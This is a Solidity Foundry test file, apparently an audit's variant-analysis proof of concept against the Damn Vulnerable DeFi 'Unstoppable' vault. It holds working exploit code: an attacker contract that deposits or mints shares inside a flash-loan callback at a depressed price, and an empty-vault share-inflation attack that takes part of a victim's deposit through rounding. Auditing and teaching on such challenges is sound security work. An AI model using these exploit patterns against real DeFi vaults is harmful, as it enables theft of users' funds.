// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

// 第 4 階段 variant-analysis 的 PoC，說明見 audit-context/VARIANTS-U1.md
// 共同根因：UnstoppableVault.totalAssets() 把即時的 DVT 餘額當成帳本（L72）

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {UnstoppableVault} from "../../src/unstoppable/UnstoppableVault.sol";
import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";

/// 借款人：在 callback 裡對 vault 做一個動作，然後正常還款
contract CallbackAttacker is IERC3156FlashBorrower {
    enum Action { Deposit, Mint, Redeem }

    UnstoppableVault immutable vault;
    DamnValuableToken immutable token;
    Action action;
    uint256 value; // Deposit：存入的 DVT；Mint / Redeem：shares 數量

    constructor(UnstoppableVault _vault, DamnValuableToken _token) {
        vault = _vault;
        token = _token;
        _token.approve(address(_vault), type(uint256).max);
    }

    function depositBefore(uint256 assets) external {
        vault.deposit(assets, address(this));
    }

    function attack(uint256 loan, Action _action, uint256 _value) external {
        (action, value) = (_action, _value);
        vault.flashLoan(this, address(token), loan, "");
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external returns (bytes32) {
        if (action == Action.Deposit) vault.deposit(value, address(this));
        else if (action == Action.Mint) vault.mint(value, address(this));
        else vault.redeem(value, address(this), address(this));
        return keccak256("IERC3156FlashBorrower.onFlashLoan");
    }

    function redeemAll() external {
        vault.redeem(vault.balanceOf(address(this)), address(this), address(this));
    }
}

contract UnstoppableVariants is Test {
    address deployer = makeAddr("deployer");
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");
    DamnValuableToken token;
    UnstoppableVault vault;
    CallbackAttacker bot;

    function setUp() public {
        vm.startPrank(deployer);
        token = new DamnValuableToken();
        vault = new UnstoppableVault(token, deployer, deployer);
        bot = new CallbackAttacker(vault, token);
        vm.stopPrank();
    }

    function _seedVault() internal {
        vm.startPrank(deployer);
        token.approve(address(vault), 1_000_000e18);
        vault.deposit(1_000_000e18, deployer);
        token.transfer(address(bot), 10e18); // 和 player 一樣 10 DVT
        vm.stopPrank();
    }

    function _deployerCanRedeem() internal view returns (uint256) {
        return vault.previewRedeem(vault.balanceOf(deployer));
    }

    /// V1：callback 中 deposit，用被壓低的價格買 shares
    function test_V1_depositInCallback_steals() public {
        _seedVault();
        bot.attack(400_000e18, CallbackAttacker.Action.Deposit, 6e18);
        assertEq(vault.balanceOf(address(bot)), 10e18, "6 DVT bought 10 shares");
        bot.redeemAll();
        console.log("V1 attacker 10 ->", token.balanceOf(address(bot)));
        assertGt(token.balanceOf(address(bot)), 13.99e18);
        assertLt(_deployerCanRedeem(), 1_000_000e18);
    }

    /// C1：callback 中 mint，和 V1 相同
    function test_C1_mintInCallback_steals() public {
        _seedVault();
        bot.attack(400_000e18, CallbackAttacker.Action.Mint, 10e18);
        assertEq(token.balanceOf(address(bot)), 4e18, "10 shares cost 6 DVT");
        bot.redeemAll();
        console.log("C1 attacker 10 ->", token.balanceOf(address(bot)));
        assertGt(token.balanceOf(address(bot)), 13.99e18);
        assertLt(_deployerCanRedeem(), 1_000_000e18);
    }

    /// C2：callback 中 redeem，用被壓低的價格賣 shares，攻擊者自己賠錢
    function test_C2_redeemInCallback_losesMoney() public {
        _seedVault();
        bot.depositBefore(10e18);
        bot.attack(400_000e18, CallbackAttacker.Action.Redeem, 10e18);
        console.log("C2 attacker 10 ->", token.balanceOf(address(bot)));
        assertLt(token.balanceOf(address(bot)), 10e18);
        assertGt(_deployerCanRedeem(), 1_000_000e18);
    }

    function _inflate() internal {
        vm.startPrank(deployer);
        token.transfer(attacker, 100e18 + 1);
        token.transfer(victim, 199e18);
        vm.stopPrank();
        vm.startPrank(attacker);
        token.approve(address(vault), 1);
        vault.deposit(1, attacker); // 空的 vault：1 wei DVT 換 1 wei share
        token.transfer(address(vault), 100e18); // 直接轉帳，把 1 wei share 的價格推高
        vm.stopPrank();
        vm.prank(victim);
        token.approve(address(vault), type(uint256).max);
    }

    /// C3：空的 vault 被推高價格，受害者存款時被無條件捨去吃掉一部分
    function test_C3_inflationOnEmptyVault_steals() public {
        _inflate();
        vm.prank(victim);
        vault.deposit(199e18, victim);
        assertEq(vault.balanceOf(victim), 1, "1.99 rounded down to 1");
        vm.prank(attacker);
        vault.redeem(1, attacker, attacker);
        console.log("C3 attacker 100 ->", token.balanceOf(attacker));
        console.log("C3 victim 199 ->", vault.previewRedeem(1));
        assertGt(token.balanceOf(attacker), 149e18);
    }

    /// C3 的限制：受害者存太少時 shares 捨去為 0，solmate 會 revert，錢不會被偷
    function test_C3_smallDepositReverts() public {
        _inflate();
        vm.prank(victim);
        vm.expectRevert(bytes("ZERO_SHARES"));
        vault.deposit(50e18, victim);
    }

    /// C3 的限制：已經有大額存款時（本題的部署狀態），攻擊者只會賠錢
    function test_C3_seededVault_losesMoney() public {
        _seedVault();
        _inflate();
        vm.prank(victim);
        vault.deposit(199e18, victim);
        vm.startPrank(attacker);
        uint256 out = vault.balanceOf(attacker) == 0 ? 0 : vault.redeem(vault.balanceOf(attacker), attacker, attacker);
        vm.stopPrank();
        assertLt(out, 100e18);
    }
}
